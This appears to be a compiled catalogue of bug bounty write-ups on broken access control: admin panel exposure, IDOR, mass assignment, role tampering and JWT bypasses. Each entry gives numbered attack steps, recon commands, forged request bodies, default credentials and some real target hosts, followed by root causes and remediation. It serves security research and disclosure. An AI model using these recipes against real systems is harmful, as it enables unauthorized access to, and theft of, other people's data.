- Request with **no** `Authorization` header -> `401` (`OAuth2PasswordBearer` raises because the header is missing).
- Request with **any** value -> `200`: `Authorization: Bearer x`, or a JWT with a bogus HS256 signature.
- Contrast: sibling endpoints in the same app that DO use a validating dependency return `401 {"detail":"Could not validate credentials"}` even with a junk token (e.g. `/users/me`, `/admin/*`). Test **each** endpoint individually — the router can be mixed.

## Detection recipe

1. Fetch `/openapi.json` (FastAPI/uvicorn often exposes it) and list endpoints whose `security` includes `OAuth2PasswordBearer`.
2. For each, compare `no-header` vs `Authorization: Bearer x` vs a bad-signature JWT.
3. `401` no-header + `200` with junk bearer == vulnerable.
4. Fingerprint the server: `Server: uvicorn` header is a strong hint the app is FastAPI.

## Impact

Broken authentication -> broken access control. Read endpoints become fully anonymous for anyone who adds any bearer value. Check separately whether write handlers validate (they often do), which bounds severity to confidentiality.

## Observed

`rico.scapp.swisscom.com` — Swisscom 'Reports Storage API' (FastAPI/uvicorn). `GET /reports` and `GET /reports/{id}` accepted any bearer value (only a missing header was rejected); `GET /reports/{id}/attachment`, `/tags`, `/tags/suggest`, `/ratings/{id}` were fully anonymous. All POST/PUT/DELETE correctly returned `401`. Exposed 93 threat-intel reports incl. 5 `TLP:AMBER+STRICT`. See finding RICO-01.

## Remediation

Depend on a token-validating function (`Depends(get_current_user)`) on every endpoint, not just `Depends(oauth2_scheme)`.
Root cause: N/A (reference technique, no target context)

---

## Exposed Admin Panel With No Authentication Found via Screenshot Recon

**Target:** Bug bounty target (redacted)

**Severity/Bounty:** High

1. Enumerate subdomains: subfinder -dL wildcard.txt -rl 20 -recursive -o subdomain.txt.
2. Probe live hosts on common ports: cat subdomains.txt | httpx-toolkit -ports 443,80,8080,8000,8888 -threads 100 > alive.txt.
3. Screenshot everything: cat alive.txt | aquatone.
4. Review the screenshot gallery - an admin panel is visible.
5. Open the panel - it requires no login at all and grants full administrative access.
Root cause: The administrative interface was deployed publicly without any authentication layer.

> Source: https://medium.com/@ranjanyadav2003/how-i-accessed-an-admin-panel-without-touching-the-keyboard-43ad45a06f8d

---

## Unauthenticated Merchant API Exposes Order and Cart Data via /api/{MerchantID}

**Target:** large e-commerce platform

1. Read `robots.txt` and note the entry `Disallow: /api/`.
2. Request the hidden API directly with no session: `GET /api/{MerchantID}` and `GET /api/{MerchantID}/secure-cart`.
3. Observe 200 responses containing merchant identifiers, order and cart data — no authentication is enforced.
4. Enumerate merchant IDs sequentially to harvest other tenants' records.
Root cause: The `/api/{MerchantID}` endpoints were hidden only by robots.txt and enforced no authentication or tenant check, so any caller could read other merchants' records by ID.

> Source: https://medium.com/@CipherHawk/unveiling-hidden-vulnerabilities-a-journey-into-e-commerce-security-db7993b788cc

---

## Publicly Exposed Swagger UI Reveals Unauthenticated Admin API Routes

**Target:** platform with an administrative back end

1. Discover API documentation paths during content discovery: `/swagger`, `/swagger-ui`, `/api-docs`, `/openapi.json`.
2. Enumerate the documented routes and flag administrative ones (user create/update/delete, configuration).
3. Send the admin routes directly with a low-privileged or missing session.
4. If they respond, create an admin account or modify configuration to take over the platform.
Root cause: The Swagger documentation for internal/admin APIs was publicly reachable and the documented endpoints lacked authentication/authorization, exposing administrative operations.

> Source: https://medium.com/@rezauditore/improper-access-control-generic-how-i-gained-full-control-over-an-admin-panel-c82587a1a09f

---

## Broken Access Control — Client-Supplied up_votes and is_pinned Accepted on Comment Creation

**Target:** coding-practice community platform (VDP)

**Severity/Bounty:** - (VDP swag)

1. Post a comment and capture the create-comment request in Burp.
2. Observe that the response contains `up_votes` and `is_pinned` fields.
3. Replay the create request with `up_votes: 99999` and `is_pinned: true` added to the body.
4. Confirm the server persists the client-supplied values — unlimited likes and self-pinned comments.
Root cause: The comment-create handler accepted client-controlled up_votes and is_pinned values instead of deriving them server-side, letting any user award unlimited votes and pin their own content.

> Source: https://medium.com/@RaunakGupta1922/exploiting-bac-unlimited-likes-in-comment-sections-64f173b951fe

---

## Registration Endpoint Exposes the Admin Panel (JWT Login Path to /auth/register)

**Target:** ui.dev.example.com

1. Recon the target and note that every path redirects to `https://ui.dev.example.com/auth/jwt/login`.
2. Change `login` to `register` in the URL and open the registration form.
3. Fill it in and register — you are logged in as a demo user (Jane Doe).
4. Explore the UI: devices, configurations, notifications, then chat — read other users' chats.
5. Escalate from the self-registered account to administrative functionality.
Root cause: The JWT login endpoint had a reachable self-service registration path (`/auth/register`) that provisioned an account with access to the admin UI, and the app trusted the resulting session without role checks.

> Source: https://medium.com/@nagashygaballah/hacking-impact-acees-admin-panel-a4326a36e208

---

## Client-Side Redirect Is the Only Protection on an Amusement Park Admin Dashboard

**Target:** large amusement park (Philippines)

1. Browse the target; a URL briefly renders the admin dashboard before redirecting to login.
2. Capture the response in Burp and find the JavaScript that performs the redirect.
3. Remove/block the redirect script (or intercept and drop the redirect response) and reload the admin page.
4. Enumerate admin paths from the source and access the dashboard, extracting sensitive data.
Root cause: The admin dashboard was protected only by a client-side JavaScript redirect to login, so blocking the script or intercepting the response left the admin interface accessible.

> Source: https://medium.com/hacking101/behind-the-scenes-how-i-hacked-one-of-the-largest-amusement-park-in-the-philippines-be38566ed563

---

## Exposed RabbitMQ Admin Panel with Default guest:guest Credentials

**Target:** target.com (bug bounty)

1. Google-dork for exposed admin interfaces: `site:target.com inurl:Admin OR inurl:login`.
2. One result is an unprotected RabbitMQ management/admin panel.
3. Try the default credentials `guest:guest` — login succeeds.
4. Read the panel: broker configuration, queues, and potential database connection strings.
5. Report the default-credential access and the exposed internal configuration.
Root cause: The RabbitMQ management interface was internet-exposed and still accepted the default `guest:guest` credentials, exposing broker configuration and connection details.

> Source: https://ghostman01.medium.com/guest-admin-a7c70aa10ddb

---

## Admin Portal Access via Login Response Manipulation (status/userDetails)

**Target:** penetration test (retail portal, 5+ stores)

1. Log in and intercept the login response in Burp (Response interception / HTTP Response Editor).
2. The response contains `{"status":false,"user_Details":"user"}`-style fields.
3. Rewrite it to `{"status":true,"user_Details":"admin"}` and forward to the browser.
4. The app loads the admin portal with admin privileges — server info, configuration, network controls.
5. Confirm access to multiple stores and report the weak role verification.
Root cause: The front end trusted the `status` and `user_Details` fields in the login response for role decisions instead of re-checking the role server-side, so response manipulation granted admin access.

> Source: https://medium.com/@anonymousshetty2003/how-i-got-access-to-an-admin-portal-by-response-manipulation-d2abeec7ce58

---

## Vehicle-Manufacturer Mobile App — Tampering the Phone Number Returns Any Customer's PII

**Target:** prominent vehicle manufacturer's mobile app

1. Install the app and bypass SSL pinning (Frida/Objection).
2. Log in with your own phone number via the OTP flow.
3. Capture all requests and find the one that sends your phone number to fetch account data.
4. Replace your phone number with the victim's in that request.
5. The response returns the victim's name, address, insurance number, licence number, engine number, VIN and more.
Root cause: The mobile API identified the account solely by the client-supplied phone number without binding it to the authenticated session, so changing the number returned any customer's PII.

> Source: https://medium.com/@thelazypentester/who-needs-credentials-when-you-have-the-phone-number-fc0c8f51b87e

---

## Registration Role Parameter Flip (role:false -> true) Grants Admin Access

**Target:** VAPT target (order management app)

1. Register a normal account and intercept the registration request/response in Burp.
2. Note that the response body contains `"role": false`.
3. Replay the registration with the same JSON body but set `"role": true`.
4. Log in with the created account — the UI exposes the admin panel.
5. Read all orders (customer and payment data) from the admin view.
Root cause: The registration endpoint accepted a client-supplied `role` flag and persisted it, so flipping it to true during account creation produced an admin account.

> Source: https://medium.com/@0xbugatti/easy-admin-access-by-gaming-with-json-5ec5313e2236

---

## Exposed backup Directory Leaks CSR Tooling — Refund, Promo Service and Order System Takeover

**Target:** retail website (shop.com)

1. Fuzz for directories: `ffuf -w raft-medium-directories.txt -u https://shop.com/FUZZ` — `backup` returns 303.
2. Walk the backup directory and read the leaked customer-service HTML pages; their AJAX calls document internal endpoints and parameters.
3. Bug 1: `POST /v2/issueRefund` with `{"agent":"test","orderNumber":<your order>}` returns 200 and refunds the order (confirmed when the charge disappeared).
4. Bug 2: attack the promo service the same way — the endpoints accept arbitrary promo codes/amounts without server-side validation.
5. Bug 3: hit the service-order system endpoints found in the backup pages to read/modify any customer's service orders.
6. Report each as broken access control with the leaked page as the discovery path.
Root cause: A publicly served backup directory exposed internal customer-service tooling and undocumented API endpoints that performed refunds, promo grants and order changes without authentication or authorization.

> Source: https://medium.com/@l_s_/honey-you-left-the-apis-open-again-c382a3a2d917

---

## Role Downgrade Leaves Old Session Tokens Valid — Privilege Escalation

**Target:** widely used collaborative platform

1. Create an admin account and capture its session token(s).
2. Have the workspace owner downgrade that account to a normal member.
3. Without logging in again, replay an admin-only action (add/remove member, change settings) using the captured token.
4. The action still succeeds — role changes are not enforced against existing sessions.
5. Report the stale-privilege escalation: a demoted or removed admin keeps control until the token expires.
Root cause: Authorization was evaluated from the role stored in the session/token at login time and never re-checked against the current role, so a downgraded admin's existing token retained admin rights.

> Source: https://medium.com/@Zero-Ray/privilege-escalation-in-collaborative-platforms-bugbounty-e1e240384b43

---

## IDOR in Staff Management Lets an Admin Create a SuperAdmin

**Target:** hackme.com (staff management app)

1. Log in as SuperAdmin and inspect the staff-management functions (add staff with 5 role levels).
2. Create a normal admin user, then log in as that admin.
3. The admin can create staff but the UI does not offer the SuperAdmin role.
4. Replay the create-staff request with the role set to SuperAdmin (the role value is client-supplied).
5. The SuperAdmin account is created — vertical privilege escalation beyond the intended model.
Root cause: The staff-creation endpoint trusted the client-supplied role value and did not enforce the caller's own role ceiling, so an admin could create a SuperAdmin account.

> Source: https://medium.com/@mrro0o0tt/idor-allows-an-admin-to-add-superadmin-which-is-not-allowed-239fcc82ff69

---

## GraphQL Role Tampering (role=ADMINISTRATION) and Token Removal — 10x BAC and Admin Panel ATO

**Target:** MERN-stack admin dashboard (bug bounty)

1. Map the scope and find the administration dashboard with no visible registration.
2. Fuzz the register endpoint and try replacing `login` with `register` — both fail.
3. Recognise the stack (GraphQL + React + Node) and read the JS bundles: GraphQL errors appear in the console during auth.
4. Search the JS for auth/logic keywords, find the GraphQL mutation used at registration, and create a user.
5. In the create/update-user mutation, set `"role":"ADMINISTRATION"` — the server accepts it and the admin panel opens.
6. Inside the panel, remove the `Authorization` header from requests to user/order/store CRUD calls — they return 200 OK, confirming mass broken access control.
Root cause: The GraphQL API trusted a client-supplied `role` field on user creation/update and its CRUD resolvers did not enforce authentication or authorization, so role tampering plus token removal gave full admin-panel access.

> Source: https://medium.com/@0xbugatti/js-review-and-abuse-graphql-result-10xbac-admin-panel-ato-0f013fe471ea

---

## Invitation Deletion IDOR — Mass Unauthorized Removal of Invited Members

**Target:** app.target.com (multi-tenant platform)

1. Invite a user to your workspace and capture `POST /invitations/delete` — the JSON body is `{"accountId":<id>,"email":"<invitee>"}`.
2. Create a second account/workspace and note that only your own invitations can be deleted in the UI.
3. Replay the delete request with another tenant's `accountId` (and its invitee email) — the invitation is deleted.
4. Iterate/collect accountIds to delete invitations across tenants (mass unauthorized deletion).
5. Report the missing ownership check on the invitation object.
Root cause: The invitation-delete endpoint authorized the request against the caller's session but never verified that the `accountId` in the body belonged to the caller, so invitations in other tenants could be deleted.

> Source: https://medium.com/@ahmedsamirghallab/how-i-turned-a-low-hanging-fruit-bug-into-mass-unauthorized-deletion-of-invited-members-6f195deffe11

---

## Paid Streaming Content Exposed via a Direct Cloud-Storage Link in the Page Source

**Target:** subscription video/audio streaming service

1. While using the paid service, open the page source and search for `storage`, `container`, `firebase`, `APIkey` — you find a direct link to the content container.
2. Open the link in an incognito/separate browser — it works without authentication.
3. The container lists every video and audio file (content keys) for the whole library.
4. Paste a content key into the URL and download the file — lifetime access without a subscription.
5. Report the broken access control / public bucket exposure.
Root cause: The streaming app embedded a direct link to a public cloud-storage container, so the paid content was readable and downloadable by anyone without authentication or entitlement checks.

> Source: https://medium.com/@enigma_/a01-broken-access-control-and-a05-security-misconfiguration-leads-to-unauthenticated-access-to-0897e3bec491

---

## Privilege Escalation Through the Admin Impersonation Feature

**Target:** Bugcrowd program (impersonation-enabled platform)

1. Note the platform has an "impersonate user" feature for admins (login as another user).
2. Log in as a low-privileged user and capture the impersonation request/response shape.
3. Replay the impersonation call from the low-privileged session (or with a tampered target user id) — the server does not re-check that the caller is an admin.
4. The response issues a session for the target account.
5. Impersonate an administrator and use the resulting session for full control.
Root cause: The impersonation endpoint relied on the UI to hide the feature instead of enforcing an admin check server-side, so a low-privileged user could impersonate any account including admins.

> Source: https://medium.com/@0x_xnum/privilege-escalation-via-impersonation-features-feature-c49cf3a3dc03

---

## WhatsApp Group Co-Admin Can Remove the Group Owner

**Target:** WhatsApp (Meta)

1. Create a WhatsApp group and note the owner/admin permission model (the owner cannot be removed by admins).
2. Add a second participant and promote them to admin.
3. As the co-admin, attempt to remove the owner through the group-admin UI/API.
4. The removal succeeds, contradicting the documented permission model.
5. Report to Meta as a broken access-control flaw in group administration.
Root cause: The group-removal authorization checked the actor's admin role but not the target's owner role, so a co-admin could remove the group creator.

> Source: https://huntrai.medium.com/how-i-discovered-a-critical-vulnerability-in-whatsapps-admin-system-ce0a3f2bbcb2

---

## Unauthenticated Salesforce Aura action on an Experience Cloud site exposed user data

**Target:** marketplace.intel.com (Salesforce Experience Cloud)

**Severity/Bounty:** Not stated

1. Fingerprint Salesforce: probe `/aura`, `/s/sfsites/aura`, `/sfsites/aura`, `/s/aura`, `/s/fact` (or run `nuclei -t misconfiguration/salesforce-aura.yaml`).
2. Capture a legitimate Aura POST carrying `message`, `aura.context` and `aura.token` from the community site.
3. Replay it unauthenticated with a server-side action descriptor such as `apex://Core_UtilityController/ACTION$fetchUser` inside `message`.
4. The Aura endpoint executes the Apex action without an authenticated session and returns user/record data.
Root cause: The Aura endpoint is reachable anonymously and does not authorise the requested Apex action against the caller's session and context.

> Source: https://clarkvoss.medium.com/making-small-things-big-972cf772bb5a

---

## Five logic bugs on one page: frontend-only field locks and role over-permission (EUR 1,500)

**Target:** Redacted SaaS (student/parent portal)

**Severity/Bounty:** EUR 1,500

1. Open a record you can only partially edit; the edit form disables fields but leaves the Save button active.
2. Remove the `disabled` attribute in DevTools (or replay the request in Burp) and submit your own values for the locked fields - the server accepts them.
3. Repeat for the parent role: capture the request and add the contact fields the UI hides; the server saves them although parents should only read them.
4. Enumerate the remaining role/field combinations on the same page - each hidden field is another authorization check that may exist only in the UI.
Root cause: Field-level authorization and editability are enforced only in the browser; the API accepts any field present in the request body regardless of role or record state.

> Source: https://infosecwriteups.com/break-the-logic-5-different-perspectives-in-single-page-1500-5aa09da0fe7a

---

## Unauthenticated Shopify admin panel via a guessed admin.php path ($2,900)

**Target:** plus-website.shopifycloud.com (Shopify)

**Severity/Bounty:** $2,900 (CVSS 4.6 medium)

1. Dork/enumerate for admin panels on the target's cloud subdomains.
2. Request `https://plus-website.shopifycloud.com/admin.php?_page=1` with no session.
3. The full admin panel renders for an anonymous user - broken access control from unauthenticated to admin.
4. Report with the exact path and the missing-auth observation; Shopify scored it 4.6 medium because the panel's actions were limited.
Root cause: An administrative interface was deployed without any authentication or authorization gate, relying only on the URL being unknown.

> Source: https://infosecwriteups.com/sometimes-times-the-best-hack-is-no-hack-at-all-2900-shopify-bug-bounty-38531b279c67

---

## API keys bypass the account acceptance period and allow payment processing

**Target:** Public bug bounty program (commerce sandbox)

**Severity/Bounty:** Not stated (privilege escalation)

1. Register a new account; note that a 2-3 day acceptance period blocks authenticated actions such as payment processing and invoice creation.
2. Mint an API key from `commerce/account/apiKeys`.
3. Use that key against the commerce endpoints while the account is still unaccepted - payment processing and invoice creation succeed.
4. Confirm with a fresh unaccepted account that no approval is needed, then report the acceptance gate as bypassed.
Root cause: The acceptance-period check is applied to the session/UI but not to API-key authentication, so a key issued to an unaccepted account carries full privileges.

> Source: https://x-vector.medium.com/privilege-escalation-leads-to-making-authenticated-actions-payment-processing-creating-invoices-2cf808d517ed

---

## Admin registration page reachable by changing /login to /register exposed 10K+ students

**Target:** Exam portal (redacted)

**Severity/Bounty:** Not stated (critical)

1. Browse the login page at `https://target/login`; change the path to `/register`.
2. The server serves the admin registration page - role selection is not enforced server-side.
3. Register yourself as an admin and log in.
4. The admin panel exposes student logins (emails, phones), webcam images captured every 5 minutes, and exam answer keys which can be edited.
Root cause: The registration route renders the admin signup form and creates privileged accounts for any anonymous visitor; the role is never validated against an invite or an admin session.

> Source: https://infosecwriteups.com/how-i-hacked-exam-portal-and-got-access-to-10k-users-data-including-webcams-ec2262b43df7

---

## Admin panel bypass by dropping the redirect extension on a university portal

**Target:** University portal (redacted)

**Severity/Bounty:** Not stated

1. Request the portal; it redirects to a login page with a `.jsp` extension.
2. Request the domain without the redirect extension (`https://portal.target.com`).
3. The admin panel loads without authentication.
4. Read all student and professor records (names, emails, phone numbers) and add yourself as a student.
Root cause: The redirect/login gate is attached to one URL form; the same application is served at another path that never performs the authentication check.

> Source: https://medium.com/@digant_15/my-first-valid-bug-bypass-the-admin-panel-e859e72a1b7d

---

## Team-invite endpoint trusts client-supplied role and inviter id (privilege escalation)

**Target:** Private bug bounty program (team app)

**Severity/Bounty:** Not stated

1. Capture the invite request: it takes `teamId`, `inviterId`, `email` and `roleName` (`member` or `admin`).
2. Strip the cookies and the Authorization header - the server still returns 200 and sends the invite, so it trusts the parameters only.
3. As a team member, send the invite with `roleName=admin` and the admin's `inviterId` - the invited account joins as admin.
4. The admin's id is not public; invite the victim into your own team and read their id from the acceptance/notification request, or find it in team API responses.
Root cause: The invitation mutation authorizes on request parameters (inviter id, role) rather than on the caller's session, so any member can mint admin invitations.

> Source: https://abdelhameedghazy.medium.com/broken-access-control-leads-to-full-team-takeover-and-privilege-escalation-6f50174f29ce

---

## Broken access control plus a role-change endpoint escalated a creator to account manager

**Target:** Private program (redacted) - /v1/... API

**Severity/Bounty:** Not stated

1. Two roles exist: creator (limited) and account owner/manager (full). Log in as the creator and map every API call.
2. Most endpoints return 403, but `GET /v1/account/customer/users?includeDetails=true` returns the organisation's users with email, phone, UUID and address.
3. One write endpoint also answers 200: `PUT /v1/myaccountapi/account/customers/users/<UUID>/status` with `{"status":"DISABLED","userId":"<UUID>"}` deactivates any user.
4. Then `PUT /v1/myaccountapi/billing/customers/users/<UUID>/roles` with body `[1]` (1 = account manager, 2 = creator) upgrades the creator account.
5. Log in again - the account now has account-manager privileges (full PII and management access).
6. Report the read IDOR, the status-change BAC and the role-change privilege escalation as one chain.
Root cause: The role and status endpoints authorise by session only, never checking the caller's role or that the target user belongs to the caller's organisation, so a low-privilege creator can read PII and promote itself.

> Source: https://medium.com/@Hossam.Mesbah/broken-access-control-misconfiguration-beautiful-privilege-escalation-e4fdfd018efa

---

## Cross-user default payment method swap with only an API token check

**Target:** Private HackerOne program (example.com) - /api/v1/users/<id>/default_payment_method/<id>

**Severity/Bounty:** Not stated

1. Create two accounts; on user1 add two payment methods (swap is only meaningful with two).
2. The payment method ids are sequential and the swap request is `PUT /api/v1/users/<user_id>/default_payment_method/<payment_id>` with an `X-Api-Token` header.
3. Note that the app validates only the token and never cross-checks the token's owner against `<user_id>`.
4. Using user2's `X-Api-Token`, send the swap request with user1's user id and payment id - it returns success and user1's default card changes.
5. Report the missing ownership check (BAC/IDOR) with both accounts' tokens and the before/after default-method state.
Root cause: The swap endpoint authorises on the presence of a valid API token but never verifies that the token belongs to the user in the path, so any user can change another user's default payment method.

> Source: https://xcoder074.medium.com/bac-idor-how-my-father-credit-card-help-me-to-find-this-access-control-issue-7ff7c1ae463e

---

## ZDFheute: the live-show moderation Google Doc was public and world-writable

**Target:** ZDFheute (ZDF, Germany) - live moderation document

**Severity/Bounty:** Not stated (responsible disclosure)

1. Watch a recording of the live show; for a split second the moderator's laptop screen shows an open Google Docs editor with the document URL.
2. Open that URL in a private window - the document loads without authentication.
3. Check permissions: anonymous users have read *and write* access, and any Google account can view the full version history (about two years of edits).
4. The document carries the editorial communication for the live show and viewer-submitted questions, including viewers' personal data; writing to it means injecting content into what the host reads on air.
5. Document the public link, the permission state and a redacted sample, then report (ZDF fixed it quickly).
Root cause: The moderation document was shared as 'anyone with the link can edit' and the link was exposed on air, so anyone could read two years of editorial and viewer data and inject content into a live broadcast.

> Source: https://medium.com/@cybercitizen.tech/how-we-breached-zdfheute-live-on-television-7530509b91be

---

## Chaining IDOR + BAC + info disclosure to download millions of death certificates

**Target:** US state government vital-records portal (redacted)

**Severity/Bounty:** Not stated (reported to authorities, mitigated)

1. Register an application for a death certificate and note the registration ID format: `ACK/Z/2022/xxxxxx` - ACK is the acknowledgement prefix, Z the document type, and the last six digits a sequential number.
2. Increment/decrement the numeric part and re-request it: other citizens' records come back with name and place of death - a plain IDOR on the record number.
3. Intercept the response of the record request: it also leaks the applicant's phone number (BAC/over-exposure).
4. Harvest historical/JS-discovered URLs for the portal (the article's "extremely powerful tool" is URL archaeology: wayback/gau over the site) and look for the certificate-download handler.
5. The download endpoint takes an `EncodedID`; feed it the ID from a victim record and the server returns the full death certificate as a PDF.
6. Chain the three: enumerate record IDs -> read the leaked fields -> fetch the PDF. Estimated impact was millions of records, so it was reported directly to the authorities.
Root cause: Three separate flaws line up on the same object: a sequential public record id with no ownership check, an over-broad response that leaks applicant PII, and a download endpoint that trusts a client-supplied encoded id without re-checking entitlement.

> Source: https://debprasadbanerjee502.medium.com/hacking-government-millions-of-death-certificate-easy-2c28e67e22c9

---

## Mass-assignment of `is_owner:true` let an administrator take over the organisation and delete the owner

**Target:** Private program (redacted) - /v1.2/organization endpoints

**Severity/Bounty:** Not stated (triaged medium, later duplicate)

1. Create two accounts in the same organisation: one Owner, one Administrator. The UI shows the Administrator cannot change organisation settings.
2. Intercept the Owner's settings traffic and note a JSON field `"is_owner":"true"` on the member-update call.
3. From the Administrator account, replay the member update with the owner flag injected:
   `PUT /v1.2/organization/<org-id>/qid/<admin-email>` with body `{"is_owner":true}`.
4. The server accepts it - the Administrator is now also an owner.
5. To remove the real owner you need their user id: `GET /v1.2/organization/<org-id>/user` discloses member ids.
6. Send `DELETE /v1.2/organization/<org-id>/user/<owner-id>` - the owner is removed and the attacker owns the organisation.
Root cause: The member-update endpoint binds every JSON field straight onto the stored user record, including the privileged `is_owner` flag, and the delete endpoint only checks organisation membership rather than the caller's role.

> Source: https://medium.com/@kashyapherry147/privilege-escalation-to-remove-the-owner-from-the-organization-c029292a5d55

---

## Forced browsing a private team page by reusing the app's own empty-list hash as the authorisation key

**Target:** Private program (redacted) - /teams/<id>/<key>

**Severity/Bounty:** Bounty paid (amount not stated)

1. In a program where admins invite members into private teams, try the obvious: `/team/1234` returns Forbidden, and no request parameter offers an IDOR.
2. Browse your own team URLs and read the whole path: `/teams/1337/d751713988987e9331980363e24189ce?page=1&per_page=10`.
3. Note that `d751713988987e9331980363e24189ce` is `md5("[]")` - the "unique key" is not a per-team secret at all, it is a constant derived from an empty JSON array.
4. Reuse the same key with a victim's 4-digit team id: `/teams/<victim_id>/d751713988987e9331980363e24189ce?page=1&per_page=10`.
5. The server returns the private team's member list - no proxy tooling needed, just reading the URL you already had.
Root cause: The route treats a constant, guessable hash (md5 of an empty array) as the team's authorisation token, so possession of any team URL grants access to every team with an enumerable id.

> Source: https://medium.com/@mrd17x/scoring-for-a-very-simple-bug-you-dont-always-need-proxy-tools-872a832f83ea

---

## Swapping /auth/user for /auth/company with the leaked service JWT let a normal user rewrite company credentials and lock out 1M+ accounts

**Target:** Private program (redacted.com) with third-party auth service redacted2.com

**Severity/Bounty:** Not stated

1. The login flow posts to a third-party auth host (`POST /auth/user/login` on redacted2.com) and requires an `Authorization: Bearer <JWT>` that the app supplies.
2. Directory brute force finds no extra endpoints, but a fresh private window with Burp capturing from the start reveals `POST /auth/company/login` - the service's own account login, with name/password in the body and the JWT in the response.
3. The route names are parallel: `/auth/user/login`, `/auth/user/update`, `/auth/user/change-password` vs the `/auth/company/...` equivalents.
4. As a normal user, replay your own update and change-password calls with `/auth/company/...` and swap your bearer token for the company JWT.
5. The responses leak all internal subdomains and IPs, and the company account's name/password can be rewritten.
6. Changing the company name breaks the first login every user depends on: new sessions get "wrong password" instead of a token, so every user is locked out (verified in a private window, then reverted).
Root cause: The third-party auth service exposes the tenant's own account-management routes on the same host as user routes, and the company JWT is a usable bearer for them, so a normal user can modify the tenant credentials every login depends on.

> Source: https://medium.com/@NiGHt.Hunter.101/block-1m-users-from-accessing-their-accounts-by-taking-over-third-party-service-6e1a8f4ed385

---

## Google dorking the admin panel's indexed internal pages bypassed authentication and exposed all user PII

**Target:** Private program (redacted.com) - separate admin and employee panels

**Severity/Bounty:** Not stated

1. Map the estate first: Shodan plus Google dorks reveal that admin and employee panels live on different domains.
2. On the admin panel, rate limiting blocks brute force after five tries; default creds, SQLi and fuzzing all fail.
3. Stop attacking the login and ask what the search engines already indexed: `site:redacted2.com inurl:redacted2.com`.
4. The results include internal-sounding page titles ("add new member", management screens).
5. Open the indexed URLs directly - the pages render without any authentication and expose all users' PII.
6. Report the unauthenticated endpoints with the dork that surfaced them and a redacted sample.
Root cause: Administrative pages were crawlable and directly reachable without a session check, so the login gate protected only the UI path and not the underlying endpoints.

> Source: https://medium.com/@NiGHt.Hunter.101/bypass-admin-panel-using-google-fetch-all-users-data-data-breach-886b8e8eb360

---

## Open sign-up on a sub-subdomain gave access to every private repo and the whole organisation ($2000)

**Target:** Private program: sserver.services.target.com (client-hosting SaaS)

**Severity/Bounty:** USD 2000 (critical)

1. The program scopes `target.com` but explicitly excludes `*.target.com` (clients get custom subdomains). Enumerate anyway, with a small wordlist of infrastructure words (app, dev, service, app-dev, services).
2. `services.target.com` resolves but errors; Google-dork its children: `site:*.services.target.com` reveals `public.services.target.com`.
3. Continue enumerating under `services.target.com` and find `sserver.services.target.com` - a login page for what looks like an internal source-control portal.
4. Read the URL: `/sign-in?returnTo=%2F`. Swap `sign-in` for `register`, `get-started`, `sign-up` - a working sign-up form appears.
5. Register with your own email and log in. New accounts are granted access to all shared code: private repositories, secret files, API keys and admin credentials.
6. That is an organisation takeover (and client data exposure). Report immediately; the team removed public access within 40 minutes and rotated credentials.
7. Lesson: hidden subdomains of a subdomain often host the admin/SSO surface, and `/sign-in` is worth mutating to `/sign-up`.
Root cause: An internal source-management portal was exposed on a nested subdomain with self-registration enabled, and new accounts were granted organisation-wide repository access by default.

> Source: https://infosecwriteups.com/unauthorized-sign-up-on-subdomain-of-subdomain-leading-to-organization-takeover-worth-2000-a7199952d80b

---

## Mass-assigning the allowedPlatforms array at user creation gave one account access to every tenant

**Target:** Multi-tenant workforce platform (private program)

**Severity/Bounty:** Not stated (full account takeover)

1. The platform runs many companies; every account has dozens of user roles. Test access control role by role - request/response tampering, dorking for hidden endpoints, Wayback and AlienVault for old paths.
2. All role changes are enforced server-side, so shift to the user-creation request: it carries `platform` (the tenant/account id), `uzrole` (role) and `allowedplatforms`.
3. `allowedplatforms` is a JSON array of platform ids. Add ids of other tenants you should never see, keep your own valid `platform`/`uzrole`, and forward.
4. The server returns `200 OK` and echoes the expanded array in the created user object - the extra tenants are now authorised for that account.
5. Log in as the new user and open each added platform: full access to other companies' data (the response even shows `status: VALIDATED`, `allowedPlatforms: [...]`).
6. Report the mass-assignment/tenant-isolation break; it is a full cross-tenant account takeover.
Root cause: The user-creation endpoint binds the client-supplied `allowedPlatforms` array directly to the new account without validating that each tenant belongs to the caller, breaking tenant isolation.

> Source: https://medium.com/@xerox0x1/full-account-take-over-by-very-simple-trick-b4025a53047c

---

## CVE-2022-21500: Oracle E-Business Suite self-registration exposed every employee's details via Proxy Report

**Target:** Oracle E-Business Suite (CVE-2022-21500) - OA_HTML/ibeCAcpSSOReg.jsp

**Severity/Bounty:** Not stated (CVE, critical)

1. Search Shodan/nuclei templates for the CVE: `shodan search 'http.title:"Oracle" ibeCAcpSSOReg'` or run the nuclei CVE-2022-21500 template against candidate hosts (1,042 hits at the time).
2. Open `https://<host>/OA_HTML/ibeCAcpSSOReg.jsp` - it offers self-registration even though it should be internal.
3. Register with any email, complete the form and use the emailed credentials to log into the internal portal.
4. Inside, go to Configuration -> Manage Proxies -> Run Proxy Report.
5. In the Username box type any letter (`a`, `b`, `c`...) and run the report - the endpoint matches usernames with a wildcard and returns every employee's details for that letter.
6. Walking the alphabet dumps the full employee directory (names, emails, ids) from an unauthenticated self-registration foothold.
7. Report the unauthenticated registration plus the wildcard search; CVE-2022-21500 covers the exposure.
Root cause: The self-service registration endpoint is publicly reachable and the internal Proxy Report performs a prefix/wildcard user lookup without authorisation, so any self-registered user can enumerate the whole employee directory.

> Source: https://medium.com/@feliperomano_27022/explora%C3%A7%C3%A3o-de-cve-2022-21500-e79b6d809ccc

---

## University registration restricted to @wur.nl bypassed with an @wur.nl.<attacker-domain> email

**Target:** Wageningen University (wur.nl) - public VDP

**Severity/Bounty:** Not stated (accepted)

1. The registration form only accepts university addresses. Test what \"only\" means before assuming it is enforced server-side.
2. Try the parser-confusion variants on the email field: `attacker@wur.nl.attacker.com` (domain-suffix check), `attacker@attacker.com@wur.nl`, `victim@wur.nl@attacker.com`, `attacker@attacker.com.wur.nl`.
3. `email=attacker@wur.nl.attacker.com` was accepted and the account was created and could log in - the validator only checked that the string *contained* `wur.nl`.
4. Also test parameter pollution and duplicate keys (`email=victim@target.com&email=attacker@gmail.com`, `email2=`), JSON arrays (`email=[\"a@target.com\",\"b@gmail.com\"]`), and client-side response manipulation (`status:false` -> `status:true`) to reveal post-registration endpoints.
5. After login the account still needs activation: the activation mail goes to the address you registered, so confirm it and check whether activation is really tied to the university domain.
6. Report the weak validator (it must parse the domain and compare the host, not substring-match).
Root cause: The registration validator substring-matches the university domain inside the email string instead of parsing the address, so any domain that embeds `wur.nl` passes.

> Source: https://khaledyassen.medium.com/how-i-bypassed-the-registration-validation-and-logged-in-with-the-company-email-14eb12c45fb5

---

